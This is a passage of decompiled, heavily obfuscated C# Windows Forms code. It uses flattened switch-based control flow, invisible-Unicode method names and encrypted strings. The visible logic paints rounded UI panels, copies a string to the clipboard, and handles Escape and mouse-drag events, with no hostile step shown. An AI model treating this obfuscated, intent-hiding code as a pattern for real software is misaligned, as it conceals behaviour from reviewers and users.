												end_IL_0226:
												break;
											}
											break;
										}
									}
								}
								Pen pen3 = new Pen(Color.FromArgb(12, 0, 0, 0), 1f);
								try
								{
									graphics.DrawLine(pen3, 10, height - 2, width - 11, height - 2);
								}
								finally
								{
									if (pen3 != null)
									{
										while (true)
										{
											IL_028c:
											int num7 = 747596949;
											while (true)
											{
												switch ((num2 = (uint)(num7 ^ 0x56573055)) % 3)
												{
												case 2u:
													break;
												default:
													goto end_IL_0291;
												case 1u:
													goto IL_02af;
												case 0u:
													goto end_IL_0291;
												}
												goto IL_028c;
												IL_02af:
												((IDisposable)pen3).Dispose();
												num7 = (int)(num2 * 1098515538) ^ -1778624099;
												continue;
												end_IL_0291:
												break;
											}
											break;
										}
									}
								}
								Pen pen4 = new Pen(color3, 1f);
								try
								{
									graphics.DrawPath(pen4, graphicsPath);
									return;
								}
								finally
								{
									if (pen4 != null)
									{
										while (true)
										{
											IL_02e4:
											int num8 = 816545790;
											while (true)
											{
												switch ((num2 = (uint)(num8 ^ 0x56573055)) % 3)
												{
												case 2u:
													break;
												default:
													goto end_IL_02e9;
												case 1u:
													goto IL_0307;
												case 0u:
													goto end_IL_02e9;
												}
												goto IL_02e4;
												IL_0307:
												((IDisposable)pen4).Dispose();
												num8 = ((int)num2 * -1831169503) ^ -203010621;
												continue;
												end_IL_02e9:
												break;
											}
											break;
										}
									}
								}
							}
							}
							break;
						}
					}
				}
				finally
				{
					if (graphicsPath != null)
					{
						while (true)
						{
							IL_0324:
							int num11 = 1916967444;
							while (true)
							{
								switch ((num2 = (uint)(num11 ^ 0x56573055)) % 3)
								{
								case 0u:
									break;
								default:
									goto end_IL_0329;
								case 1u:
									goto IL_0347;
								case 2u:
									goto end_IL_0329;
								}
								goto IL_0324;
								IL_0347:
								((IDisposable)graphicsPath).Dispose();
								num11 = ((int)num2 * -1649403276) ^ 0x35FF70A7;
								continue;
								end_IL_0329:
								break;
							}
							break;
						}
					}
				}
			}
			}
			goto IL_000d;
			IL_0045:
			graphics = P_1.Graphics;
			graphics.SmoothingMode = SmoothingMode.AntiAlias;
			width = _mC.Width;
			num = 1962889514;
			goto IL_0012;
		}

		static bool _200B_206C_206A_200F_200F_202A_200F_206B_206A_200E_202E_206B_202E_206F_202E_206C_206A_202A_206C_202B_202C_206D_200C_206A_202A_206D_200B_202C_202C_202C_200E_202A_200E_202E_206C_200D_202A_206A_206E_200C_202E(Control P_0)
		{
			return P_0.Enabled;
		}

		static Graphics _206A_202D_206F_206D_200E_206D_200C_202D_202C_206B_206C_206B_202E_206F_202D_200C_202C_206A_206C_202A_202B_202A_206C_202C_206E_200F_206D_202D_206C_200D_206F_200E_206F_206A_200B_206D_206D_202A_206D_206E_202E(PaintEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static void _200E_206E_206F_206F_206F_202B_202A_206B_202E_202B_206F_200E_206A_202C_200F_206E_200F_200B_202C_206D_206B_202C_202E_202B_206B_202C_202A_206F_200B_200B_206E_202E_206A_206A_202E_202E_200C_200C_206D_202C_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

		static int _206D_206D_200E_200E_200E_206D_202C_206E_202E_206C_206B_200E_206F_202B_200D_206B_206D_200D_206B_206A_200B_202D_200F_200B_200D_206C_206C_202C_206B_206A_200D_200E_200B_206B_206B_206D_206B_206E_200C_200D_202E(Control P_0)
		{
			return P_0.Width;
		}

		static int _206D_202C_200D_206C_200E_202A_200E_206F_200B_206D_206B_200D_206C_206C_200B_206C_206B_206C_206C_206E_202B_206C_206E_202E_200F_200E_206A_200C_202D_200F_206B_206B_202C_206B_206F_200B_206D_200D_200B_202B_202E(Control P_0)
		{
			return P_0.Height;
		}

		static Color _202D_200C_200B_202E_206F_206C_206E_206E_202E_206E_206F_200C_202D_202C_200C_206E_202A_206F_206B_202D_206C_200C_206D_200E_206B_202D_200E_202D_206F_202C_206A_200D_206E_200D_200E_202C_206E_200B_200C_202E_202E(Control P_0)
		{
			return P_0.BackColor;
		}

		static Color _206B_206E_206F_200B_202B_200D_206D_206F_200C_206A_206F_200B_200D_200B_206C_200D_202B_200C_206B_200E_206A_202A_206E_206D_206F_206F_206C_206E_206A_206D_202D_200E_206F_202E_206E_206B_206A_200F_206D_202C_202E(Color P_0, float P_1)
		{
			return ControlPaint.Light(P_0, P_1);
		}

		static Color _206F_202B_206A_202B_200D_202B_202C_206E_200E_200F_202D_200F_200D_202C_202E_206F_206C_200E_202D_206D_206D_202B_200E_202A_202C_206D_200E_206A_200D_200D_206F_206E_206A_206C_206B_206A_202D_202A_202B_202B_202E(Color P_0, float P_1)
		{
			return ControlPaint.Dark(P_0, P_1);
		}

		static Pen _202C_206A_206D_202B_202E_206A_200B_202B_202B_202A_206E_202C_200D_206B_200E_202E_206A_206B_200D_206E_206A_202D_200C_200F_202D_206C_202D_202C_206F_206D_206F_202D_206E_206B_202E_200D_200E_202E_200D_202D_202E(Color P_0, float P_1)
		{
			return new Pen(P_0, P_1);
		}

		static void _202A_206B_200B_206A_200C_206C_200C_206E_200F_206B_206F_202D_202E_200D_202C_202B_202E_202D_206F_206D_206D_200C_202B_206E_206E_202A_200B_206A_200F_202A_206A_200C_202A_200C_200E_202A_202C_200D_206E_206B_202E(Graphics P_0, Pen P_1, int P_2, int P_3, int P_4, int P_5)
		{
			P_0.DrawLine(P_1, P_2, P_3, P_4, P_5);
		}

		static void _200D_200F_202C_206D_200B_200D_200B_202A_206D_206C_206B_206A_202B_200D_200E_206C_202E_200C_200B_206D_200F_202D_200F_206E_200E_202C_200C_200B_202E_202C_206F_206C_206C_200F_206C_202B_206C_202C_200B_206D_202E(IDisposable P_0)
		{
			P_0.Dispose();
		}

		static void _202A_206D_206B_202C_200F_206C_200C_206F_202A_202E_202C_200C_200F_206A_206B_206B_206D_200B_202A_206D_206E_206F_200E_200F_206C_202C_200B_202A_200F_206D_202B_202C_206B_206D_206F_202A_200F_206E_206A_206C_202E(Graphics P_0, Pen P_1, GraphicsPath P_2)
		{
			P_0.DrawPath(P_1, P_2);
		}
	}

	[CompilerGenerated]
	private sealed class _TJ
	{
		public bool _uC;

		public string _1C;

		public void _CG()
		{
			int num = 0;
			while (true)
			{
				uint num3;
				if (num < 6)
				{
					try
					{
						if (_1C != null)
						{
							goto IL_000f;
						}
						string data = "";
						goto IL_003e;
						IL_003e:
						Clipboard.SetDataObject(data, copy: true, 8, 100);
						int num2 = 1128571481;
						goto IL_0014;
						IL_000f:
						num2 = 671239651;
						goto IL_0014;
						IL_0014:
						switch ((num3 = (uint)(num2 ^ 0x31E81915)) % 3)
						{
						case 2u:
							break;
						case 1u:
							goto IL_0031;
						default:
							_uC = true;
							return;
						}
						goto IL_000f;
						IL_0031:
						data = _1C;
						goto IL_003e;
					}
					catch
					{
						try
						{
							Thread.Sleep(180);
						}
						catch
						{
						}
					}
					num++;
					goto IL_006d;
				}
				int num4 = 1325094544;
				goto IL_0072;
				IL_0072:
				switch ((num3 = (uint)(num4 ^ 0x31E81915)) % 3)
				{
				case 0u:
					break;
				default:
					return;
				case 2u:
					continue;
				case 1u:
					return;
				}
				goto IL_006d;
				IL_006d:
				num4 = 599739214;
				goto IL_0072;
			}
		}

		static void _200B_206A_200B_206F_206D_206A_206B_200C_202C_200F_200F_200D_206F_202A_200D_202D_200D_200D_202B_202C_200E_202C_202B_202B_202B_206D_202B_202D_206A_200C_202A_200F_206F_202A_202A_206B_200B_200B_202D_200D_202E(object P_0, bool P_1, int P_2, int P_3)
		{
			Clipboard.SetDataObject(P_0, P_1, P_2, P_3);
		}

		static void _200B_202E_202C_200B_200C_202C_200D_206C_200D_206E_202C_202E_206A_200D_200C_206E_202C_200D_202A_200E_200C_206A_202B_200D_202B_206D_202A_206F_206A_202E_200B_206E_200C_206C_206D_202E_202C_206A_200D_200C_202E(int P_0)
		{
			Thread.Sleep(P_0);
		}
	}

	[CompilerGenerated]
	private sealed class _kD
	{
		public Color _qh;

		public Form _cI;

		public bool _uj;

		public Point _Df;

		public int _Fh;

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _RH(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, 33, 33), 10);
			try
			{
				SolidBrush solidBrush = new SolidBrush(_qh);
				try
				{
					P_1.Graphics.FillPath(solidBrush, graphicsPath);
				}
				finally
				{
					if (solidBrush != null)
					{
						while (true)
						{
							IL_003d:
							int num = -691551329;
							while (true)
							{
								uint num2;
								switch ((num2 = (uint)(num ^ -1534076207)) % 3)
								{
								case 2u:
									break;
								default:
									goto end_IL_0042;
								case 1u:
									goto IL_0060;
								case 0u:
									goto end_IL_0042;
								}
								goto IL_003d;
								IL_0060:
								((IDisposable)solidBrush).Dispose();
								num = (int)((num2 * 1510854494) ^ 0x5EC9D31);
								continue;
								end_IL_0042:
								break;
							}
							break;
						}
					}
				}
			}
			finally
			{
				if (graphicsPath != null)
				{
					while (true)
					{
						IL_007c:
						int num3 = -1773222766;
						while (true)
						{
							uint num2;
							switch ((num2 = (uint)(num3 ^ -1534076207)) % 3)
							{
							case 2u:
								break;
							default:
								goto end_IL_0081;
							case 1u:
								goto IL_009f;
							case 0u:
								goto end_IL_0081;
							}
							goto IL_007c;
							IL_009f:
							((IDisposable)graphicsPath).Dispose();
							num3 = ((int)num2 * -1289182602) ^ -1773951996;
							continue;
							end_IL_0081:
							break;
						}
						break;
					}
				}
			}
			string text;
			if (_Fh != 0)
			{
				while (true)
				{
					int num4 = -1827762293;
					while (true)
					{
						uint num2;
						switch ((num2 = (uint)(num4 ^ -1534076207)) % 5)
						{
						case 0u:
							break;
						case 4u:
							goto IL_00ec;
						case 2u:
							goto IL_0105;
						case 3u:
							goto IL_011e;
						default:
							goto IL_0137;
						}
						break;
						IL_011e:
						if (_Fh != 2)
						{
							num4 = (int)(num2 * 1445086892) ^ -1298548054;
							continue;
						}
						goto IL_0145;
						IL_00ec:
						if (_Fh != 1)
						{
							num4 = ((int)num2 * -422863534) ^ 0x321B2FCB;
							continue;
						}
						goto IL_0161;
						IL_0105:
						if (_Fh != 5)
						{
							num4 = (int)((num2 * 294374474) ^ 0xE30D25);
							continue;
						}
						goto IL_0153;
					}
					continue;
					IL_0161:
					text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(1300501390);
					break;
					IL_0137:
					text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1375720638);
					break;
					IL_0145:
					text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1353244724);
					break;
					IL_0153:
					text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1002036952);
					break;
				}
			}
			else
			{
				text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(628027026);
			}
			string s = text;
			Font font = new Font(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1309552890), 15f, FontStyle.Bold);
			try
			{
				SolidBrush solidBrush2 = new SolidBrush(_yG(_qh));
				try
				{
					StringFormat format = new StringFormat
					{
						Alignment = StringAlignment.Center,
						LineAlignment = StringAlignment.Center
					};
					P_1.Graphics.DrawString(s, font, solidBrush2, new RectangleF(0f, 0f, 34f, 34f), format);
				}
				finally
				{
					if (solidBrush2 != null)
					{
						while (true)
						{
							IL_01ed:
							int num5 = -890139013;
							while (true)
							{
								uint num2;
								switch ((num2 = (uint)(num5 ^ -1534076207)) % 3)
								{
								case 0u:
									break;
								default:
									goto end_IL_01f2;
								case 1u:
									goto IL_0210;
								case 2u:
									goto end_IL_01f2;
								}
								goto IL_01ed;
								IL_0210:
								((IDisposable)solidBrush2).Dispose();
								num5 = ((int)num2 * -1590360276) ^ 0x5BA865DB;
								continue;
								end_IL_01f2:
								break;
							}
							break;
						}
					}
				}
			}
			finally
			{
				if (font != null)
				{
					while (true)
					{
						IL_022d:
						int num6 = -647722313;
						while (true)
						{
							uint num2;
							switch ((num2 = (uint)(num6 ^ -1534076207)) % 3)
							{
							case 0u:
								break;
							default:
								goto end_IL_0232;
							case 2u:
								goto IL_0250;
							case 1u:
								goto end_IL_0232;
							}
							goto IL_022d;
							IL_0250:
							((IDisposable)font).Dispose();
							num6 = ((int)num2 * -896278274) ^ -1816625441;
							continue;
							end_IL_0232:
							break;
						}
						break;
					}
				}
			}
		}

		public void _eI(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = default;
			Region clip = default;
			while (true)
			{
				int num = 1276707304;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x71EE958E)) % 5)
					{
					case 2u:
						break;
					case 3u:
						graphicsPath = _Nd(new Rectangle(0, 0, _cI.Width - 1, _cI.Height - 1), 12);
						num = (int)(num2 * 396026921) ^ -619856152;
						continue;
					case 0u:
						clip = P_1.Graphics.Clip;
						num = ((int)num2 * -769613556) ^ -714241557;
						continue;
					case 1u:
						P_1.Graphics.SetClip(graphicsPath, CombineMode.Intersect);
						num = (int)(num2 * 913097829) ^ -2045979869;
						continue;
					default:
					{
						SolidBrush solidBrush = new SolidBrush(_qh);
						try
						{
							P_1.Graphics.FillRectangle(solidBrush, 0, 0, _cI.Width, 4);
						}
						finally
						{
							if (solidBrush != null)
							{
								while (true)
								{
									IL_00d7:
									int num3 = 2002154464;
									while (true)
									{
										switch ((num2 = (uint)(num3 ^ 0x71EE958E)) % 3)
										{
										case 0u:
											break;
										default:
											goto end_IL_00dc;
										case 2u:
											goto IL_00fa;
										case 1u:
											goto end_IL_00dc;
										}
										goto IL_00d7;
										IL_00fa:
										((IDisposable)solidBrush).Dispose();
										num3 = (int)(num2 * 1995716843) ^ -1913420475;
										continue;
										end_IL_00dc:
										break;
									}
									break;
								}
							}
						}
						P_1.Graphics.Clip = clip;
						Pen pen = new Pen(_Kj, 1f);
						try
						{
							P_1.Graphics.DrawPath(pen, graphicsPath);
						}
						finally
						{
							if (pen != null)
							{
								while (true)
								{
									IL_013f:
									int num4 = 596182531;
									while (true)
									{
										switch ((num2 = (uint)(num4 ^ 0x71EE958E)) % 3)
										{
										case 0u:
											break;
										default:
											goto end_IL_0144;
										case 2u:
											goto IL_0162;
										case 1u:
											goto end_IL_0144;
										}
										goto IL_013f;
										IL_0162:
										((IDisposable)pen).Dispose();
										num4 = ((int)num2 * -1237260413) ^ -1050093352;
										continue;
										end_IL_0144:
										break;
									}
									break;
								}
							}
						}
						graphicsPath.Dispose();
						return;
					}
					}
					break;
				}
			}
		}

		public void _qk(object P_0, KeyEventArgs P_1)
		{
			if (P_1.KeyCode != Keys.Escape)
			{
				return;
			}
			while (true)
			{
				int num = -1008244403;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1889003473)) % 3)
					{
					case 2u:
						break;
					default:
						return;
					case 1u:
						goto IL_002c;
					case 0u:
						return;
					}
					break;
					IL_002c:
					_cI.DialogResult = DialogResult.Cancel;
					_cI.Close();
					num = (int)((num2 * 2142730855) ^ 0xEFAC32);
				}
			}
		}

		public void _Oe(object P_0, MouseEventArgs P_1)
		{
			if (P_1.Button != MouseButtons.Left)
			{
				return;
			}
			while (true)
			{
				int num = -744468718;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1662062763)) % 3)
					{
					case 0u:
						break;
					default:
						return;
					case 1u:
						goto IL_002f;
					case 2u:
						return;
					}
					break;
					IL_002f:
					_uj = true;
					_Df = Control.MousePosition;
					num = (int)(num2 * 185040765) ^ -535538525;
				}
			}
		}

		public void _UI(object P_0, MouseEventArgs P_1)
		{
			if (!_uj)
			{
				return;
			}
			Point mousePosition = default;
			while (true)
			{
				int num = 178329147;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x76816702)) % 5)
					{
					case 4u:
						break;
					default:
						return;
					case 1u:
						mousePosition = Control.MousePosition;
						num = (int)((num2 * 687167593) ^ 0x3B166992);
						continue;
					case 2u:
						_cI.Left += mousePosition.X - _Df.X;
						num = ((int)num2 * -1567574782) ^ 0x41483C55;
						continue;
					case 3u:
						_cI.Top += mousePosition.Y - _Df.Y;
						_Df = mousePosition;
						num = ((int)num2 * -476635297) ^ 0x1EC78C02;
						continue;
					case 0u:
						return;
					}
					break;
				}
			}
		}

		public void _YH(object P_0, MouseEventArgs P_1)
		{
			_uj = false;
		}

		static Graphics _202C_206A_200D_202A_206D_206B_206E_200C_206F_200C_202B_200F_202B_206B_206D_206D_200D_202D_200F_202B_202B_202B_206C_206E_202D_206B_202C_202C_200D_206E_206E_206C_206C_200B_200C_200F_206A_202D_206F_200D_202E(PaintEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static void _206F_200C_202A_200C_200E_206A_200E_200E_200B_200B_200F_202E_206B_206E_200E_206F_206F_200E_206A_206C_206B_202A_206D_206F_206C_202E_206D_202D_206C_200D_206F_200B_206D_200C_200F_202E_206E_202D_202C_206D_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

		static SolidBrush _200F_200E_202A_206F_200B_206E_206F_202E_206B_206A_202C_202A_206F_206C_202D_202E_200E_202C_206F_206D_202D_206B_200D_206F_200C_206D_202B_200F_206E_206A_206C_200E_206A_200C_206A_200F_206B_206D_206F_202E_202E(Color P_0)
		{
			return new SolidBrush(P_0);
		}

		static void _200B_206E_202E_206A_202A_202A_206A_206A_206A_202E_200F_200B_206B_202D_202E_206C_200B_206B_206E_200E_206D_202B_202E_202E_206D_202D_200E_200C_200F_202C_202E_206D_200E_200D_200E_200E_206F_202D_202C_202B_202E(Graphics P_0, Brush P_1, GraphicsPath P_2)
		{
			P_0.FillPath(P_1, P_2);
		}

		static void _206A_202C_202D_206A_200E_200C_206A_200F_206F_206E_206B_200E_202A_202C_202C_206F_200D_202B_200B_202D_200B_202C_200B_202D_202B_206F_200D_206A_202A_202B_200F_206B_200D_202B_202D_206E_206E_206D_202E_200E_202E(IDisposable P_0)
		{
			P_0.Dispose();
		}

		static Font _206E_202B_200E_202B_202E_206F_202E_202D_200E_202B_202C_202A_200F_200B_206E_206F_200C_202A_200D_202A_200E_202B_206B_200D_206A_206C_206E_202B_206A_202C_202A_200D_202D_200B_202E_206E_202E_200D_200F_206E_202E(string P_0, float P_1, FontStyle P_2)
		{
			return new Font(P_0, P_1, P_2);
		}

		static StringFormat _206E_202D_200F_206C_206A_200E_200B_200F_200E_206E_206B_202B_202B_200B_202A_202C_206C_200F_202A_202A_200F_202D_206C_202E_206D_206A_200D_202D_200B_202A_202D_206B_200B_206F_202A_202B_206B_206E_206A_200F_202E()
		{
			return new StringFormat();
		}

		static void _202E_206D_202A_206A_200C_200B_202C_200B_202B_206E_206E_206C_200B_200E_200B_206B_202E_202C_202C_202A_206D_200E_206F_200F_200D_202B_206B_202C_202D_206C_206C_202C_206B_206D_206B_200C_206D_206A_202C_200E_202E(StringFormat P_0, StringAlignment P_1)
		{
			P_0.Alignment = P_1;
		}

		static void _202E_202D_206D_206D_206F_206A_206C_206E_202D_200E_202E_206D_200F_206B_206B_202E_200D_206E_202D_202B_206F_200B_202E_202D_206A_206D_206A_202E_202A_206F_200C_200F_200F_200B_206F_206C_206A_206D_206E_206F_202E(StringFormat P_0, StringAlignment P_1)
		{
			P_0.LineAlignment = P_1;
		}

		static void _206C_202E_206D_206E_206E_200D_200F_200B_206B_206C_206D_200F_202C_206A_206F_206C_206B_206A_202E_202B_202A_202A_202A_206D_200C_206C_206A_206A_202C_202D_200F_206D_202D_206D_202B_202B_200F_200B_200D_202E_202E(Graphics P_0, string P_1, Font P_2, Brush P_3, RectangleF P_4, StringFormat P_5)
		{
			P_0.DrawString(P_1, P_2, P_3, P_4, P_5);
		}

		static int _200D_206F_206D_202B_200C_206F_206E_206A_202E_200F_200B_206A_202C_202D_206A_200C_206B_202E_202D_200C_206E_200D_206B_206B_200D_200D_202B_206B_202D_202A_200B_202C_206C_200E_200E_200B_206A_200D_202B_200C_202E(Control P_0)
		{
			return P_0.Width;
		}

		static int _206A_202D_206A_206F_206D_202A_206E_202A_206B_206D_202B_206F_202D_206F_206D_200B_202A_200E_200C_202B_206F_206B_206A_206E_200B_200F_206D_206D_202D_206C_206C_200E_206E_200C_206D_200C_206E_206F_206F_202E(Control P_0)
		{
			return P_0.Height;
		}

		static Region _206A_202E_202B_200C_206D_200D_200C_200C_206B_200F_200B_200C_206C_200E_202B_206A_200D_202E_200C_202A_206C_200C_206F_200B_206F_202E_200D_206E_200C_200B_202A_200D_206E_202E_206F_202C_206D_202D_200B_200F_202E(Graphics P_0)
		{
			return P_0.Clip;
		}

		static void _200E_206E_202C_202B_200B_200E_206C_202D_202A_206D_202B_206C_206D_202C_200B_206F_206D_206B_200E_200C_202B_206C_202A_206C_202B_206F_200E_200F_200C_206D_206A_200F_200D_202B_200F_200B_206A_206F_200F_202E(Graphics P_0, GraphicsPath P_1, CombineMode P_2)
		{
			P_0.SetClip(P_1, P_2);
		}

		static void _206D_202E_202B_202C_200C_202C_206C_202C_206C_206D_206B_202C_206E_206C_200C_202C_206E_200B_206C_206E_206D_206B_200B_206F_202A_200C_206A_202E_200B_202B_206F_206F_206F_202E_202C_206B_206A_202E_202C_202D_202E(Graphics P_0, Brush P_1, int P_2, int P_3, int P_4, int P_5)
		{
			P_0.FillRectangle(P_1, P_2, P_3, P_4, P_5);
		}

		static void _206F_202B_202A_202B_206A_206E_200C_202B_200F_202C_200E_200D_206C_202E_206B_206E_206A_202E_202C_202A_200C_206F_206B_200C_202D_200D_206F_202B_200D_200D_200D_200C_206F_206E_206E_202B_206F_200C_202B_206C_202E(Graphics P_0, Region P_1)
		{
			P_0.Clip = P_1;
		}

		static Pen _206A_206B_200C_200D_200C_206A_202B_202A_206E_206B_200E_206B_206F_202D_200C_206E_202B_206B_206E_200C_202B_202D_206B_202D_202D_200E_206E_202D_206E_206F_206D_206B_202D_202C_200B_202E_206E_206E_200C_200D_202E(Color P_0, float P_1)
		{
			return new Pen(P_0, P_1);
		}

		static void _206F_206D_206A_206D_202B_206E_200B_202C_202D_200D_202E_206C_202D_206A_206E_206E_206E_200C_206F_202D_206A_202D_200F_206F_200C_200F_200D_206F_200D_206E_206F_200B_200C_200E_200F_200B_206E_202C_202C_206D_202E(Graphics P_0, Pen P_1, GraphicsPath P_2)
		{
			P_0.DrawPath(P_1, P_2);
		}

		static void _200E_206B_202D_202B_202E_206A_200D_206C_200E_206B_206B_206B_206C_202A_200F_206D_200E_206D_200F_206F_206A_202E_206C_202D_200F_202C_200C_206C_200C_206D_206C_200F_206B_202C_206C_202C_200B_206C_200B_202E_202E(GraphicsPath P_0)
		{
			P_0.Dispose();
		}

		static Keys _200C_202D_202D_200D_206D_206D_202C_206C_202E_206F_202A_200E_206D_200C_206D_202B_206B_206B_206C_200B_202D_206B_200B_200C_206D_200F_200F_202E_200C_200E_202C_206D_200F_206D_206C_206E_200B_200E_206E_202E(KeyEventArgs P_0)
		{
			return P_0.KeyCode;
		}

		static void _206F_206C_200D_206F_206A_206F_206A_206D_202A_200E_200B_206D_206F_202B_206E_202C_202C_206F_206C_200D_200D_200E_202C_200D_206D_200D_200F_206A_200C_206E_202D_206F_200E_202E_200E_206E_202A_206A_206C_202C_202E(Form P_0, DialogResult P_1)
		{
			P_0.DialogResult = P_1;
		}

		static void _206C_202C_202A_202E_206E_206C_200C_202B_200F_200E_202B_200C_202E_200E_202B_206C_206D_202C_200C_202A_200C_206F_202E_206B_206B_206F_202B_202D_206C_200B_200F_200C_206E_206B_206B_200C_200B_200E_202C_206A_202E(Form P_0)
		{
			P_0.Close();
		}

		static MouseButtons _200F_200B_200E_200E_200C_202B_206D_202A_206F_202B_206C_206B_200D_206B_202E_200D_206E_202B_200E_200F_200E_202B_200C_206D_202A_206D_206D_206C_206B_202E_200F_200F_206E_206F_202C_206A_200B_202E_202C_202D_202E(MouseEventArgs P_0)
		{
			return P_0.Button;
		}

		static Point _206B_206E_202E_200E_206E_200B_206D_206B_206A_200D_206C_200C_206E_200C_202D_202E_206B_200C_202A_206F_202B_202C_206F_206F_200D_200F_200D_206F_202C_202C_206B_206B_200B_200D_200D_202E_202D_200D_206F_206F_202E()
		{
			return Control.MousePosition;
		}

		static int _200D_202C_202E_200E_206E_202A_202C_200C_206F_206B_200D_206B_206A_200C_200D_206A_206D_206D_206C_202D_200D_202A_206E_206D_200B_202B_202E_206E_200D_202A_206B_200B_202E_206C_202E_206C_202B_206D_202D_206F_202E(Control P_0)
		{
			return P_0.Left;
		}

		static void _200D_202D_200C_206A_200F_202A_200D_202E_202E_200E_206C_202E_200F_202E_200F_202E_206A_202B_200E_206F_206B_202B_200F_200D_206F_202A_200B_200E_206F_202D_206A_202B_200B_206F_202D_202E_206C_200B_202A_200E_202E(Control P_0, int P_1)
		{
			P_0.Left = P_1;
		}

		static int _200F_202E_200C_202E_202B_206E_200D_200F_202A_202B_202B_200C_202B_202E_202B_202E_206E_202A_202E_200D_200F_200C_202D_202B_202A_202D_200E_202A_206C_200D_206E_202C_206D_202A_200D_206C_200C_200E_200B_200F_202E(Control P_0)
		{
			return P_0.Top;
		}

		static void _202C_200C_200E_206E_206F_206A_206F_206D_202E_202B_202E_202C_200F_202B_206A_206C_200F_200D_200B_200B_206F_206A_206D_202B_200E_200F_202B_206E_200F_200D_206E_206C_200C_200C_206A_206E_202C_202E_202B_202A_202E(Control P_0, int P_1)
		{
			P_0.Top = P_1;
		}
	}

	[CompilerGenerated]
	private sealed class _sf
	{
		public Form _2E;

		public bool _sd;

		public Point _0C;

		public void _3D(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, _2E.Width - 1, _2E.Height - 1), 12);
			Region clip = P_1.Graphics.Clip;
			P_1.Graphics.SetClip(graphicsPath, CombineMode.Intersect);
			SolidBrush solidBrush = new SolidBrush(_Kf);
			try
			{
				P_1.Graphics.FillRectangle(solidBrush, 0, 0, _2E.Width, 4);
			}
			finally
			{
				if (solidBrush != null)
				{
					while (true)
					{
						IL_0078:
						int num = -905009319;
						while (true)
						{
							uint num2;
							switch ((num2 = (uint)(num ^ -1442391614)) % 3)
							{
							case 2u:
								break;
							default:
								goto end_IL_007d;
							case 1u:
								goto IL_009b;
							case 0u:
								goto end_IL_007d;
							}
							goto IL_0078;
							IL_009b:
							((IDisposable)solidBrush).Dispose();
							num = (int)(num2 * 1536996893) ^ -535884500;
							continue;
							end_IL_007d:
							break;
						}
						break;
					}
				}
			}
			P_1.Graphics.Clip = clip;
			Pen pen = new Pen(_Kj, 1f);
			try
			{
				P_1.Graphics.DrawPath(pen, graphicsPath);
			}
			finally
			{
				if (pen != null)
				{
					while (true)
					{
						IL_00e0:
						int num3 = -1667720220;
						while (true)
						{
							uint num2;
							switch ((num2 = (uint)(num3 ^ -1442391614)) % 3)
							{
							case 2u:
								break;
							default:
								goto end_IL_00e5;
							case 1u:
								goto IL_0103;
							case 0u:
								goto end_IL_00e5;
							}
							goto IL_00e0;
							IL_0103:
							((IDisposable)pen).Dispose();
							num3 = (int)(num2 * 1597778308) ^ -364658251;
							continue;
							end_IL_00e5:
							break;
						}
						break;
					}
				}
			}
			graphicsPath.Dispose();
		}

		public void _yg(object P_0, KeyEventArgs P_1)
		{
			if (P_1.KeyCode != Keys.Escape)
			{
				return;
			}
			while (true)
			{
				int num = 1098221019;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x62139073)) % 3)
					{
					case 0u:
						break;
					default:
						return;
					case 2u:
						goto IL_002c;
					case 1u:
						return;
					}
					break;
					IL_002c:
					_2E.DialogResult = DialogResult.Cancel;
					_2E.Close();
					num = ((int)num2 * -106422513) ^ 0x37E65757;
				}
			}
		}

		public void _1c(object P_0, MouseEventArgs P_1)
		{
			if (P_1.Button != MouseButtons.Left)
			{
				return;
			}
			while (true)
			{
				int num = -1192193198;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1231306955)) % 3)
					{
					case 2u:
						break;
					default:
						return;
					case 1u:
						goto IL_002f;
					case 0u:
						return;
					}
					break;
					IL_002f:
					_sd = true;
					_0C = Control.MousePosition;
					num = ((int)num2 * -1022869877) ^ 0x639B9E9;
				}
			}
		}

		public void _Qf(object P_0, MouseEventArgs P_1)
		{
			if (!_sd)
			{
				return;
			}
			Point mousePosition = default;
			while (true)
			{
				int num = 1386944402;
				while (true)
